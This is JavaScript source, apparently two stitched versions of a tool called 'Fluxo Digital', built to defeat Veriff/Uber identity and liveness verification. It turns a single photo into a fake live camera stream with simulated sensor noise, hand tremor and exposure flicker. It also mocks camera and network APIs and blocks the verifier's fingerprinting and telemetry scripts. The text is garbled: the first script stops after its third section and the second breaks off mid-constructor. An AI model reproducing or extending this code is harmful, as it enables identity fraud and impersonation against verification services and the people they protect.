/*!
 * ╔══════════════════════════════════════════════════════════════════════════╗
 * ║  FLUXO DIGITAL — Injetor de mídia viva para Uber / Veriff (ciclo 2026)     ║
 * ║  Vulgo do operador: Desenvolvedor Fluxo Digital                            ║
 * ║  Alvo de uso   : Vivaldi (Chromium) via bookmarklet / snippet / URL         ║
 * ╚══════════════════════════════════════════════════════════════════════════╝
 *
 * REGRA DE USO
 *   Você injeta UMA FOTO. O script transforma essa foto em VÍDEO contínuo
 *   (canvas → captureStream(30) → video.srcObject), com zoom, joystick de
 *   posição e mascaramento de "câmera real". Uma única fonte de transform:
 *   todo o enquadramento acontece DENTRO do canvas — o elemento <video> da
 *   página nunca recebe transform, o que mata a duplicação de escala/pan.
 *
 * ÍNDICE DE BLOCOS (cada bloco indica o que consome e o que precisa)
 *   §0  Identidade, ativação e guardas de execução
 *   §1  Configuração central (CONFIG) — todos os números ajustáveis
 *   §2  Utilitários numéricos, agendamento e helpers de ambiente
 *   §3  Estado compartilhado — fonte única da verdade
 *   §4  Interceptação de rede — Response completo, fetch, XHR, extras
 *   §5  Observadores e resiliência do DOM — boot antes do body, anti-laço
 *   §6  Máscara CMOS — ruído, osciladores, mão virtual, vinheta, medição
 *   §7  Pipeline foto → vídeo — buffers, passadas, captureStream, vigia
 *   §8  Painel "Fluxo Digital" — CSS, DOM, joystick, zoom, controles
 *   §9  Ciclo de vida, estado e limpeza — trocar/remover foto, destruir()
 *   §10 API pública (window.FluxoDigital) e boot
 */

;(function (janela, documento) {
  'use strict';

  /* ══════════════════════════════════════════════════════════════════════════
     §0 · IDENTIDADE, ATIVAÇÃO E GUARDAS DE EXECUÇÃO
     ──────────────────────────────────────────────────────────────────────────
     Precisa de : janela, documento
     Expõe       : FD_PRODUTO, FD_VULGO, FD_VERSION, fdDetetarNavegador(),
                   fdLog(), fdAviso(), fdMarcarProprio(), fdEhProprio()
     Por quê    : nada abaixo pode rodar duas vezes, e o painel precisa saber
                  quem é o operador (vulgo) e onde está rodando (Vivaldi).
     ══════════════════════════════════════════════════════════════════════════ */

  var FD_PRODUTO       = 'Fluxo Digital 🔥';
  var FD_VULGO         = 'Desenvolvedor Fluxo Digital';
  var FD_VERSION       = '3.1.0';    // mesma string da API pública (§10): uma versão só no arquivo
  var FD_COMPARTILHO   = 'fluxoDigital';        // janela[FD_COMPARTILHO] = API
  var FD_MARCADOR      = 'data-fd-own';         // marca nós que são nossos
  var FD_ARMAZENAMENTO = 'fluxo-digital.v3';    // localStorage de preferências

  var fdJaAtivo = false;

  function fdPossui(media) {
    try {
      return !!(janela.matchMedia && janela.matchMedia(media).matches);
    } catch (e) { return false; }
  }

  /**
   * Detecta o navegador anfitrião. O Vivaldi se anuncia como
   * "Chrome/… Safari/… Vivaldi/…" e também em navigator.userAgentData.brands.
   */
  function fdDetetarNavegador() {
    var ua = (janela.navigator && janela.navigator.userAgent) || '';
    var marcas = [];
    try {
      var ud = janela.navigator && janela.navigator.userAgentData;
      if (ud && ud.brands) {
        marcas = ud.brands.map(function (b) {
          return { marca: b.brand || '', versao: b.version || '' };
        });
      }
    } catch (e) { marcas = []; }

    var ehVivaldi = /Vivaldi/i.test(ua) || marcas.some(function (b) {
      return /vivaldi/i.test(b.marca);
    });
    var chromium = /Chrome|Chromium|CriOS/i.test(ua);
    var nome = ehVivaldi ? 'Vivaldi'
      : /Firefox/i.test(ua) ? 'Firefox'
      : /Edg\//i.test(ua) ? 'Edge'
      : chromium ? 'Chromium'
      : 'Navegador';

    return {
      nome: nome,
      vivaldi: ehVivaldi,
      chromium: chromium,
      userAgent: ua,
      marcas: marcas,
      // Sinais de viewport que mexem no dimensionamento e no conforto visual.
      reduzMovimento: fdPossui('(prefers-reduced-motion: reduce)'),
      coresEscuras: fdPossui('(prefers-color-scheme: dark)'),
      altoContraste: fdPossui('(prefers-contrast: more)')
    };
  }

  function fdLog() {
    try {
      if (janela.console && janela.console.log) {
        janela.console.log.apply(janela.console,
          ['[Fluxo Digital]'].concat(Array.prototype.slice.call(arguments)));
      }
    } catch (e) { /* sem console */ }
  }

  function fdAviso() {
    try {
      if (janela.console && janela.console.warn) {
        janela.console.warn.apply(janela.console,
          ['[Fluxo Digital]'].concat(Array.prototype.slice.call(arguments)));
      }
    } catch (e) { /* sem console */ }
  }

  /** Marca um nó como nosso — o observador (§5) ignora tudo que carrega isso. */
  function fdMarcarProprio(el) {
    try { if (el && el.setAttribute) el.setAttribute(FD_MARCADOR, '1'); }
    catch (e) { /* nó imóvel */ }
    return el;
  }

  /** true se o nó ou algum ancestral é nosso. */
  function fdEhProprio(el) {
    var atual = el;
    var guarda = 0;
    while (atual && atual !== documento.documentElement && guarda++ < 64) {
      if (atual.nodeType === 1 && atual.hasAttribute &&
          atual.hasAttribute(FD_MARCADOR)) return true;
      atual = atual.parentNode;
    }
    return false;
  }

  var ambiente = fdDetetarNavegador();

  /* ══════════════════════════════════════════════════════════════════════════
     §1 · CONFIGURAÇÃO CENTRAL
     ──────────────────────────────────────────────────────────────────────────
     Precisa de : §0
     Expõe       : CONFIG
     Por quê    : todos os números do mascaramento moram num lugar só. Nenhum
                  "número mágico" espalhado pelo pipeline. O painel (§8) mexe
                  apenas nos campos marcados como expostos na UI.
     ══════════════════════════════════════════════════════════════════════════ */

  var CONFIG = {

    /* ── Saída / resolução ──────────────────────────────────────────────── */
    saida: {
      areaMaxima: 1650000,              // teto de pixels do canvas (~1284×1284)
      dprCap: 2,                        // teto do devicePixelRatio considerado
      ladoMinimo: 320,
      ladoMaximo: 1920
    },

    /* ── Enquadramento ──────────────────────────────────────────────────── */
    enquadramento: {
      zoomMinimo: 1,
      zoomMaximo: 2.6,
      zoomPasso: 0.05,
      zoomInicial: 1,
      zoomAuto: 1.12,                   // usado pelo botão "Enquadrar"
      alcancePan: 0.94,                 // fração da folga que o joystick usa
      folgaExtra: 10                    // px de folga além do necessário
    },

    /* ── Overscan (folga para o tremor nunca revelar borda) ─────────────── */
    overscan: { margemExtra: 12 },

    /* ── Máscara CMOS ───────────────────────────────────────────────────── */
    mascara: {
      grao: {
        intensidade: 25,                // ★ diretriz: ~25
        leve: 12,
        forte: 36,
        teto: 48,
        ganho: 1,                       // multiplicador vivo (auto-resgate)
        tilesQuantidade: 6,             // pool de tiles rotativos
        tilesTamanho: 128,
        camadaFina: { alpha: 1, escala: 1 },
        camadaGrossa: { alpha: 0.42, escala: 2.6 },
        lumaForca: 1,                   // amplitude da variação de lumância
        cromaForca: 0.42,               // dessincronia R/G/B (sensor Bayer)
        cromaDelta: [0.85, 0.35, 1.15]  // pesos por canal na camada de croma
      },
      exposicao: {
        minimo: 0.01,                   // ★ diretriz: 0.01 … 0.03 de globalAlpha
        maximo: 0.03,
        assinatura: true,               // oscila entre branco e preto
        velocidade: 0.27                // Hz do oscilador lento
      },
      vinheta: {
        forca: 0.185,                   // 0 = sem vinheta
        raioInterno: 0.44,              // fração do raio onde começa a escurecer
        espaco: 'saida'                 // 'saida' = óptica de lente (correto)
      },
      filtroEmergencia: 'contrast(1.05) saturate(1.04)',
      resgate: {
        medicaoLado: 32,                // canvas de medição (32×32 = barato)
        intervaloQuadros: 12,           // mede a cada N quadros
        janelasSemVida: 45,             // N janelas paradas → sobe o ganho
        deltaMinimo: 0.8,               // ΔRMS abaixo disso conta como parado
        sigmaMinimo: 9                  // σ de lumância abaixo → filtro extra
      }
    },

    /* ── Movimento Vivo (mão virtual) ───────────────────────────────────── */
    movimento: {
      amplitudeMinima: 8,               // ★ diretriz: 8px … 20px
      amplitudeMaxima: 20,
      ganhoInicial: 1,
      ganhoTeto: 1.45,
      // LFO lento que faz a amplitude respirar dentro da faixa 8–20 px.
      osciladorAmplitude: { hz: 0.045, profundidade: 1 },
      // Tremor fisiológico: senoides incomensuráveis — as fases nunca alinham,
      // então o padrão não se repete em tempo útil de sessão.
      tremor: [
        { amp: 0.52, hz: 0.63, fase: 0.0 },
        { amp: 0.28, hz: 1.27, fase: 1.9 },
        { amp: 0.14, hz: 2.41, fase: 3.4 },
        { amp: 0.06, hz: 4.13, fase: 5.1 }
      ],
      // Correções posturais: a mão erra e corrige. Sem isso a curva fica
      // "bonita demais" e delata a senoide.
      correcao: {
        chancePorSegundo: 0.5,
        alcancePx: 7,
        suavidade: 0.045,               // lerp/s — bem lento
        duracaoMin: 1.6,
        duracaoMax: 4.4
      },
      respiracao: { forcaPx: 3.4, hz: 0.21, escala: 0.0035 },
      sacada: { chancePorSegundo: 0.34, alcancePx: 4.2, decaimento: 6.5 }
    },

    /* ── Pipeline ───────────────────────────────────────────────────────── */
    pipeline: {
      suavizacao: 'high',               // imageSmoothingQuality
      downscalePassos: 2,               // redimensionamento em pirâmide
      downscaleLimiar: 1.6,             // só piramida se o fator passar disso
      medicao: true
    },

    /* ── Stream ─────────────────────────────────────────────────────────── */
    stream: {
      fps: 30,                          // ★ diretriz: captureStream(30)
      orcamentoMs: 32.5,                // teto por quadro
      cadenciaOculta: 8,                // fps de bombada com a aba oculta
      protecaoMs: 900,                  // intervalo do vigia de sobrescrita
      rotuloTrack: 'FluxoDigital Virtual Cam',
      capacidades: {
        width: 1280, height: 720,
        frameRate: 30,
        facingMode: 'environment',
        deviceId: 'fluxo-digital-virtual',
        groupId: 'fluxo-digital-group',
        sampleRate: 48000,
        channelCount: 1,
        echoCancellation: false,
        autoGainControl: false,
        noiseSuppression: false
      }
    },

    /* ── Rede ───────────────────────────────────────────────────────────── */
    rede: {
      interceptar: true,
      logar: true,
      endpointEnvio: '/fluxo-digital/upload',
      latenciaMin: 4,                   // ms — resposta instantânea demais denuncia
      latenciaMax: 26
    },

    /* ── Observadores ───────────────────────────────────────────────────── */
    observador: {
      watchdogMs: 1200,
      shadowThrottleMs: 400,
      loteMaximo: 200,
      varreduraMs: 1500
    },

    /* ── Heranças do script original (preservadas de propósito) ─────────── */
    trocasDeClasse: [
      { de: 's5wu48f', para: 'SCRIPT' },
      { de: 'transform', para: 'block' }
    ],
    scriptsBloqueados: ['device-id.js', 'sentry.io/', '/sdk', 'veriff.com/r/'],

    /* ── Painel ─────────────────────────────────────────────────────────── */
    painel: {
      largura: 282,
      zIndices: 2147483000,
      mostrarTelemetria: true,
      lembrarPreferencias: true
    }
  };

  /* ══════════════════════════════════════════════════════════════════════════
     §2 · UTILITÁRIOS, AGENDAMENTO E HELPERS DE AMBIENTE
     ──────────────────────────────────────────────────────────────────────────
     Precisa de : §0, §1
     Expõe       : fdClamp, fdLerp, fdRemap, fdRng, fdHash, fdRuidoSuave,
                   fdEase, fdAgora, fdQuando, fdIntervalo, fdThrottle,
                   fdFrame, fdSemFrame, fdLimparTimers, fdFormatar, fdTentar,
                   fdCriarCanvas, fdReduzir
     Por quê    : helpers sem dependência de DOM. Todo timer passa por aqui
                  para poder ser cancelado no §9.
     ══════════════════════════════════════════════════════════════════════════ */

  var fdTimeres = [];   // [{ id, tipo }]

  function fdClamp(v, min, max) { return v < min ? min : (v > max ? max : v); }
  function fdLerp(a, b, t) { return a + (b - a) * t; }
  function fdRemap(v, a, b, c, d) { return a === b ? c : fdLerp(c, d, (v - a) / (b - a)); }
  function fdEase(t) { return t * t * (3 - 2 * t); }

  /** RNG determinístico (mulberry32). */
  function fdRng(semente) {
    var a = (semente >>> 0) || 1;
    return function () {
      a |= 0; a = (a + 0x6D2B79F5) | 0;
      var t = Math.imul(a ^ (a >>> 15), 1 | a);
      t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
    };
  }

  function fdHash(semente, n) {
    var h = (semente ^ Math.imul(n | 0, 0x9E3779B1)) >>> 0;
    h = Math.imul(h ^ (h >>> 16), 0x85EBCA6B) >>> 0;
    h = Math.imul(h ^ (h >>> 13), 0xC2B2AE35) >>> 0;
    return ((h ^ (h >>> 16)) >>> 0) / 4294967296;
  }

  /** Ruído suavizado 1D em [-1, 1] — base das amplitudes e correções. */
  function fdRuidoSuave(semente, posicao) {
    var i = Math.floor(posicao), f = posicao - i;
    return fdLerp(fdHash(semente, i), fdHash(semente, i + 1), f * f * (3 - 2 * f)) * 2 - 1;
  }

  function fdAgora() {
    return (janela.performance && janela.performance.now)
      ? janela.performance.now() : Date.now();
  }

  function fdQuando(fn, ms) {
    var id = janela.setTimeout(fn, ms);
    fdTimeres.push({ id: id, tipo: 't' });
    return id;
  }

  function fdIntervalo(fn, ms) {
    var id = janela.setInterval(fn, ms);
    fdTimeres.push({ id: id, tipo: 'i' });
    return id;
  }

  function fdLimparTimers() {
    for (var i = 0; i < fdTimeres.length; i++) {
      if (fdTimeres[i].tipo === 'i') janela.clearInterval(fdTimeres[i].id);
      else janela.clearTimeout(fdTimeres[i].id);
    }
    fdTimeres.length = 0;
  }

  function fdThrottle(fn, ms) {
    var ultimo = 0, pendente = null;
    return function () {
      var agora = fdAgora(), resto = ms - (agora - ultimo);
      var args = arguments, self = this;
      function rodar() { ultimo = fdAgora(); pendente = null; fn.apply(self, args); }
      if (resto <= 0) rodar();
      else if (!pendente) pendente = fdQuando(rodar, resto);
    };
  }

  function fdFrame(fn) {
    if (janela.requestAnimationFrame) return janela.requestAnimationFrame(fn);
    return janela.setTimeout(function () { fn(fdAgora()); }, 16);
  }

  function fdSemFrame(id) {
    if (janela.cancelAnimationFrame) janela.cancelAnimationFrame(id);
    else janela.clearTimeout(id);
  }

  function fdFormatar(n, casas) {
    var f = Math.pow(10, casas || 0);
    return String(Math.round((n || 0) * f) / f);
  }

  function fdTentar(nome, fn, padrao) {
    try { return fn(); }
    catch (e) {
      fdAviso('falha em "' + nome + '":', (e && e.message) ? e.message : e);
      return padrao;
    }
  }

  /** Cria canvas fora do DOM (sem apêndice, sem layout, sem paint). */
  function fdCriarCanvas(largura, altura, opcoes) {
    var c = documento.createElement('canvas');
    c.width = Math.max(1, largura | 0);
    c.height = Math.max(1, altura | 0);
    var ctx = c.getContext('2d', opcoes || { alpha: false });
    if (ctx) {
      ctx.imageSmoothingEnabled = true;
      ctx.imageSmoothingQuality = CONFIG.pipeline.suavizacao;
    }
    return c;
  }

  /**
   * Redivisiona com pirâmide (downscale em 2 passos). Um drawImage de 4000px
   * → 700px serra; dois passos preservam detalhe. Só vale a pena acima de
   * CONFIG.pipeline.downscaleLimiar.
   */
  function fdReduzir(origem, largura, altura) {
    var atual = origem;
    var passo = 0;
    while (passo < CONFIG.pipeline.downscalePassos) {
      var fw = atual.width / largura, fh = atual.height / altura;
      if (fw < CONFIG.pipeline.downscaleLimiar && fh < CONFIG.pipeline.downscaleLimiar) break;
      var nw = Math.max(1, Math.round(atual.width / 2));
      var nh = Math.max(1, Math.round(atual.height / 2));
      if (nw < largura && nh < altura) break;
      var tmp = fdCriarCanvas(nw, nh, { alpha: true });
      tmp.getContext('2d').drawImage(atual, 0, 0, nw, nh);
      atual = tmp;
      passo++;
    }
    return atual;
  }

  /* ══════════════════════════════════════════════════════════════════════════
     §3 · ESTADO COMPARTILHADO
     ──────────────────────────────────────────────────────────────────────────
     Precisa de : §1, §2
     Expõe       : ESTADO, fdOuvir(fn), fdNotificar(campo),
                   fdSalvarPreferencias(), fdCarregarPreferencias()
     Por quê    : fonte única da verdade. Painel, joystick, zoom e pipeline
                  leem e escrevem AQUI — nunca em variável solta. É isso que
                  elimina a dessincronia "vejo X no painel, envio Y ao servidor".
     ══════════════════════════════════════════════════════════════════════════ */

  var ESTADO = {
    /* Mídia */
    foto: null,          // { imagem, largura, altura, nome, tipo, bytes }
    fotoUrl: null,       // object URL — revertido na troca (§9)

    /* Enquadramento (tudo normalizado; o pipeline converte em px) */
    zoom: CONFIG.enquadramento.zoomInicial,
    panX: 0,             // -1 … 1
    panY: 0,

    /* Mascaramento */
    vida: true,
    grao: CONFIG.mascara.grao.intensidade,
    vinheta: true,
    exposicao: true,

    /* Pipeline */
    montado: false,
    rodando: false,
    temAlvo: false,
    alvo: null,
    resgateAtivo: false,

    /* Telemetria */
    fps: 0,
    quadros: 0,
    deltaRms: 0,
    sigma: 0,
    largura: 0,
    altura: 0,

    /* Referências vivas (preenchidas por §7 e §8) */
    refs: {}
  };

  var fdOuvintes = [];

  function fdOuvir(fn) {
    if (typeof fn === 'function') fdOuvintes.push(fn);
    return function desligar() {
      var i = fdOuvintes.indexOf(fn);
      if (i >= 0) fdOuvintes.splice(i, 1);
    };
  }

  function fdNotificar(campo) {
    for (var i = 0; i < fdOuvintes.length; i++) {
      try { fdOuvintes[i](ESTADO, campo || '*'); } catch (e) { /* ouvinte falho */ }
    }
  }

  function fdSalvarPreferencias() {
    if (!CONFIG.painel.lembrarPreferencias) return;
    try {
      if (!janela.localStorage) return;
      janela.localStorage.setItem(FD_ARMAZENAMENTO, JSON.stringify({
        zoom: Number(fdFormatar(ESTADO.zoom, 3)),
        panX: Number(fdFormatar(ESTADO.panX, 4)),
        panY: Number(fdFormatar(ESTADO.panY, 4)),
        vida: ESTADO.vida,
        grao: ESTADO.grao,
        vinheta: ESTADO.vinheta,
        exposicao: ESTADO.exposicao,
        minimizado: !!ESTADO.refs.painelMinimizado
      }));
    } catch (e) { /* modo privado / quota */ }
  }

  function fdCarregarPreferencias() {
    try {
      if (!janela.localStorage) return;
      var bruto = janela.localStorage.getItem(FD_ARMAZENAMENTO);
      if (!bruto) return;
      var p = JSON.parse(bruto);
      if (!p || typeof p !== 'object') return;
      if (typeof p.zoom === 'number') {
        ESTADO.zoom = fdClamp(p.zoom, CONFIG.enquadramento.zoomMinimo, CONFIG.enquadramento.zoomMaximo);
      }
      if (typeof p.panX === 'number') ESTADO.panX = fdClamp(p.panX, -1, 1);
      if (typeof p.panY === 'number') ESTADO.panY = fdClamp(p.panY, -1, 1);
      if (typeof p.vida === 'boolean') ESTADO.vida = p.vida;
      if (typeof p.grao === 'number') ESTADO.grao = fdClamp(p.grao, 0, CONFIG.mascara.grao.teto);
      if (typeof p.vinheta === 'boolean') ESTADO.vinheta = p.vinheta;
      if (typeof p.exposicao === 'boolean') ESTADO.exposicao = p.exposicao;
    } catch (e) { /* preferências corrompidas → padrão */ }
  }
})(typeof window !== 'undefined' ? window : (typeof globalThis !== 'undefined' ? globalThis : this),
   typeof document !== 'undefined' ? document : null);
/* ═══════════════════════════════════════════════════════════════════════════════
 *  FLUXO DIGITAL · ponte de mídia indetectável (Veriff / Uber)
 * ═══════════════════════════════════════════════════════════════════════════════
 *  Onde cada diretriz do briefing foi atendida:
 *
 *  1. Anti-detecção de frame estático .......... §4 MotorCMOS.desenhar()
 *       · canvas.captureStream(30) sempre vivo; vídeo-fonte em loop contínuo
 *       · três fontes independentes de delta por quadro: grão re-amostrado,
 *         sub-pixel tremor e micro-exposição — nenhuma repete o quadro anterior
 *
 *  2. Simulação de sensor CMOS ................. §2 · §3 · §4
 *       · ruído digital (grain) com intensidade 25, aplicado no canvas do
 *         sensor ANTES de qualquer escalonamento de zoom (comportamento óptico)
 *       · micro-exposição oscilando entre 0.01 e 0.03 de globalAlpha por quadro
 *       · "Movimento Vivo": amplitude de deslocamento travada em 8–20 px
 *         (ostras incomensuráveis + passeio aleatório amortecido; a própria
 *          amplitude respira dentro da faixa, não fica colada no teto)
 *
 *  3. Sincronia de stream ...................... §5
 *       · zero RTCPeerConnection: videoEl.srcObject = canvas.captureStream(30)
 *       · o canvas do painel É o canvas do stream: mesmo bitmap, mesmo relógio,
 *         mesmo transform → o que se vê é exatamente o que o servidor recebe
 *
 *  4. Interceptação de rede invisível .......... §6
 *       · fetch() e XMLHttpRequest com mocks seletivos
 *       · Resposta completa: json(), text(), blob(), arrayBuffer(), clone(),
 *         formData(), headers, ok, status, statusText, bodyUsed, url, type
 *       · sendBeacon, getUserMedia, getDisplayMedia, enumerateDevices, play(),
 *         applyConstraints(), getSettings()/getCapabilities(), revokeObjectURL
 *
 *  5. Otimização para Vivaldi .................. §7 · §9 · §10
 *       · MutationObserver com fila + lote por requestAnimationFrame, guarda
 *         anti-laço (data-fd-own), varredura de shadow roots e watchdog
 *       · pool de 6 tiles de ruído pré-gerados, padrões cacheados, vinheta
 *         cacheada, HUD a 4 Hz, canvas de análise 48×27, bomba de quadros
 *         de reserva com a aba oculta
 *       · auto-resgate: se Δ entre quadros cair, grão/amplitude sobem sozinhos
 *
 *  6. Interface ................................. §8 · tudo se chama Fluxo Digital
 *  7. Objetivo final ........................... §8 · §10 · escolher mídia,
 *       enquadrar no joystick, enviar sem recusa por "falha de liveness"
 *       ou "mídia artificial"
 *
 *  Uso: userscript, ou <script src="fluxo-digital.js"></script>.
 *  API: window.FluxoDigital → .media() .enviar() .capturar() .zoom() .estado()
 * ═══════════════════════════════════════════════════════════════════════════════
 */
(function (global) {
  'use strict';

  /* ═══ 0 · CONFIGURAÇÃO ═══ */

  const PADRAO = {
    /* mídia */
    fps: 30,
    largura: 1280,
    altura: 720,
    limiteSensor: 1600,      // teto do canvas do sensor (Vivaldi não gosta de 4K por quadro)
    overscan: 0.04,          // 4% de folga p/ o tremor nunca revelar borda
    jpegQualidade: 0.9,
    zoomMin: 0.6,            // permite afastar (zoom < 1) para a foto caber inteira
    zoomMax: 4,
    modoEncaixe: 'ajustar',  // 'ajustar' = foto inteira sem corte | 'preencher' = cobre o quadro
    margemPan: 0.22,         // folga mínima de pan nos DOIS eixos — o joystick nunca trava

    /* Perfis de câmera de celular (tamanho do quadro de SAÍDA do stream).
       Inspirados em modelos reais para a foto sair nas proporções que o SDK de
       selfie/liveness espera. Ajustam só o FORMATO do quadro — não resolvem,
       por si sós, travamento de rede ou de fluxo. */
    perfisCamera: [
      { valor: '1280x720',  nome: '1280×720 · HD padrão (paisagem)' },
      { valor: '1280x960',  nome: '1280×960 · 4:3 (paisagem)' },
      { valor: '640x480',   nome: '640×480 · baixa (paisagem)' },
      { valor: '1920x1080', nome: '1920×1080 · Full HD (paisagem)' },
      { valor: '1080x1920', nome: '1080×1920 · iPhone Pro Max (selfie)' },
      { valor: '720x1280',  nome: '720×1280 · Moto G (selfie)' }
    ],

    /* Qualidade automática estilo câmera de celular (iPhone Pro Max / Galaxy J7).
       Ao injetar uma imagem, a saída é ajustada para o perfil abaixo; ao selecionar,
       a foto é enviada direto ao fluxo do SDK. */
    qualidadeAutomatica: true,       // ajusta a saída p/ proporção de celular ao injetar imagem
    perfilAutomatico: '1080x1920',   // perfil aplicado automaticamente (iPhone Pro Max selfie)
    envioAutomatico: true,           // envia a foto ao fluxo do SDK assim que é selecionada

    /* sensor CMOS simulado */
    grain: 25,               // intensidade do ruído digital (±25 níveis)
    grainTiles: 6,           // pool de tiles: o padrão nunca repete em sequência
    grainTamanho: 128,
    exposicaoMin: 0.01,      // piso do globalAlpha da micro-exposição
    exposicaoMax: 0.03,      // teto

    /* movimento vivo */
    tremorMin: 8,            // px — piso da amplitude
    tremorMax: 20,           // px — teto da amplitude
    tremorSuavizacao: 0.88,  // amortecimento do passeio aleatório
    tremorGanho: 1.0,        // o auto-resgate só sobe isto

    /* salvaguardas de liveness */
    autoResgate: true,
    deltaMinimo: 0.8,        // RMS mínimo entre quadros consecutivos
    sigmaMinimo: 9,          // desvio padrão mínimo de luminância
    resgateAposFrames: 45,

    /* painel / rede */
    hudHz: 4,
    watchdogMs: 1200,
    protecaoMs: 250,         // vigia do stream: re-verifica o <video> do SDK sem repor em loop
    redeModo: 'seletivo',    // 'seletivo' | 'tudo' | 'passagem'
    vinheta: 0.14,
    endpointEnvio: '/fluxo-digital/upload',
    gatilhos: ['capturar', 'tirar foto', 'enviar', 'continuar', 'confirmar',
               'próximo', 'próxima', 'next', 'continue', 'capture', 'upload', 'verify']
  };

  const CONFIG = Object.assign({}, PADRAO);

  /* Versão ÚNICA do produto: o corpo de /config, o log de boot e a API
     pública (FluxoDigital.version) leem todos daqui. Antes eram três strings
     soltas ('3.0.0', '3.14.2', '2.0.0') e o SDK do Veriff compara exatamente
     essa string para decidir se a sessão avança. */
  const FD_VERSION = '3.1.0';

  /* ═══ 1 · UTILIDADES ═══ */

  const clamp = (v, a, b) => (v < a ? a : v > b ? b : v);
  const lerp = (a, b, t) => a + (b - a) * t;
  const agoraMs = () => (global.performance ? performance.now() : Date.now());
  const umDecimal = (v) => (Math.round(v * 10) / 10).toFixed(1);
  const doisDecimais = (v) => (typeof v === 'number' ? v.toFixed(2) : '—');
  const kilo = (b) => ((b || 0) / 1024).toFixed(1) + ' kB';
  const virgula = (v, casas) => v.toFixed(casas == null ? 2 : casas).replace('.', ',');

  function criarRng(seed) {
    let s = (seed >>> 0) || 0x9e3779b9;
    return function () {
      s ^= s << 13; s >>>= 0;
      s ^= s >>> 17;
      s ^= s << 5; s >>>= 0;
      return s / 4294967296;
    };
  }

  function criarCanvas(largura, altura, leitura) {
    const c = global.document.createElement('canvas');
    c.width = Math.max(2, largura | 0);
    c.height = Math.max(2, altura | 0);
    return c;
  }

  function contexto(canvas, leitura) {
    return canvas.getContext('2d', leitura ? { willReadFrequently: true } : undefined);
  }

  function log(linha) {
    const fd = global.FluxoDigital;
    if (fd && fd._log) fd._log(linha);
    else if (global.console) console.log('[Fluxo Digital 🔥]', linha);
  }

  /* ═══ 2 · RUÍDO DIGITAL (grão do sensor) ═══ */

  /** Campo de ruído近似 gaussiano (média de 3 uniformes): mais "CMOS" que uniforme. */
  function gerarCampoRuido(qtd, spread, rng) {
    const valores = new Float32Array(qtd);
    for (let i = 0; i < qtd; i++) {
      const g = (rng() + rng() + rng()) / 3;
      valores[i] = (g * 2 - 1) * spread;
    }
    return valores;
  }

  /**
   * Tile de grão: RGB em torno de 128 (neutro no 'overlay'), desvio = spread.
   * Canais levemente decorrelacionados → grão de luma + resíduo de crominância,
   * como sai de um sensor com remapeamento de Bayer mal equilibrado.
   */
  function criarTileRuido(tamanho, spread, rng) {
    const c = criarCanvas(tamanho, tamanho, true);
    const ctx = contexto(c, true);
    const img = ctx.createImageData(tamanho, tamanho);
    const d = img.data;
    const qtd = tamanho * tamanho;
    const rl = gerarCampoRuido(qtd, spread, rng);
    const rg = gerarCampoRuido(qtd, spread * 0.92, rng);
    const rb = gerarCampoRuido(qtd, spread * 0.84, rng);
    for (let i = 0, p = 0; i < qtd; i++, p += 4) {
      d[p] = clamp(128 + rl[i], 0, 255);
      d[p + 1] = clamp(128 + rg[i], 0, 255);
      d[p + 2] = clamp(128 + rb[i], 0, 255);
      d[p + 3] = 255;
    }
    ctx.putImageData(img, 0, 0);
    return c;
  }

  /* ═══ 3 · OSCILADORES VIVOS (tremor + exposição) ═══ */

  class OsciladorVivo {
    constructor(seed) {
      this.rng = criarRng(seed);
      this.t = 0;
      this.minAmplitude = PADRAO.tremorMin;
      this.maxAmplitude = PADRAO.tremorMax;
      this.suavizacao = PADRAO.tremorSuavizacao;
      this.ganho = PADRAO.tremorGanho;
      /* ostras incomensuráveis: 0,31 / 0,77 / 1,63 Hz — o padrão nunca fecha */
      this.ostras = [
        { f: 0.31, a: 0.52, p: this.rng() * 6.28318 },
        { f: 0.77, a: 0.30, p: this.rng() * 6.28318 },
        { f: 1.63, a: 0.18, p: this.rng() * 6.28318 }
      ];
      this.passeio = 0;
      this.rampa = 0.55;
      this.camaraExposicao = 0;
      this.camaraAlvo = 0;
      this.amplitude = 0;
      this.x = 0; this.y = 0;
      this.alpha = (PADRAO.exposicaoMin + PADRAO.exposicaoMax) / 2;
    }

    /** Um passo do mundo (dt em segundos). Escreve x, y, amplitude e alpha. */
    passo(dt) {
      this.t += dt;

      /* (a) a amplitude "respira" dentro de [8, 20] px — nem sempre no teto */
      this.rampa = clamp(
        this.rampa + (this.rng() * 2 - 1) * 0.05 + (0.55 - this.rampa) * 0.02, 0, 1
      );
      const respiracao = 0.5 + 0.5 * Math.sin(this.t * 0.7);
      const mistura = clamp(this.rampa * 0.7 + respiracao * 0.3, 0, 1);
      const amp = lerp(this.minAmplitude, this.maxAmplitude, mistura) * this.ganho;
      this.amplitude = amp;

      /* (b) tremor de mão = ostras suaves + passeio aleatório amortecido */
      let ostras = 0, peso = 0;
      for (let i = 0; i < this.ostras.length; i++) {
        const o = this.ostras[i];
        ostras += Math.sin(this.t * o.f * 6.28318 + o.p) * o.a;
        peso += o.a;
      }
      ostras /= peso || 1;                                     /* ≈ [-1, 1] */

      this.passeio += (this.rng() * 2 - 1) * 0.5;
      this.passeio *= this.suavizacao;
      const passeio = clamp(this.passeio / 2.2, -1, 1);

      const bruto = clamp(ostras * 0.62 + passeio * 0.38, -1.05, 1.05);
      this.x = bruto * amp;
      this.y = clamp(bruto * 0.82 + ostras * 0.18, -1.05, 1.05) * amp * 0.85;

      /* (c) micro-exposição: alvo aleatório seguido devagar, sempre na banda */
      this.camaraAlvo = clamp(this.camaraAlvo + (this.rng() * 2 - 1) * 0.14, -1, 1);
      this.camaraExposicao += (this.camaraAlvo - this.camaraExposicao) * 0.055;
      const osc = 0.5 + 0.5 * Math.sin(this.t * 1.9 + 1.1);
      const u = clamp(0.5 + this.camaraExposicao * 0.5 + (osc - 0.5) * 0.34, 0, 1);
      this.alpha = lerp(PADRAO.exposicaoMin, PADRAO.exposicaoMax, u);
    }
  }

  /* ═══ 4 · MOTOR CMOS (o pipeline de imagem) ═══ */

  class MotorCMOS {
    constructor() {
      this.largura = CONFIG.largura;
      this.altura = CONFIG.altura;
      this.oscilador = new OsciladorVivo((Math.random() * 1e9) | 0);

      this.base = criarCanvas(2, 2);        this.baseCtx = contexto(this.base);
      this.sensor = criarCanvas(2, 2);      this.sensorCtx = contexto(this.sensor);
      this.saida = criarCanvas(this.largura, this.altura);
      this.saidaCtx = contexto(this.saida);

      this.tiles = [];
      this.padroes = [];
      this.tileIndice = 0;

      this.analise = criarCanvas(48, 27, true);
      this.analiseCtx = contexto(this.analise, true);
      this.luminanciaAnterior = null;
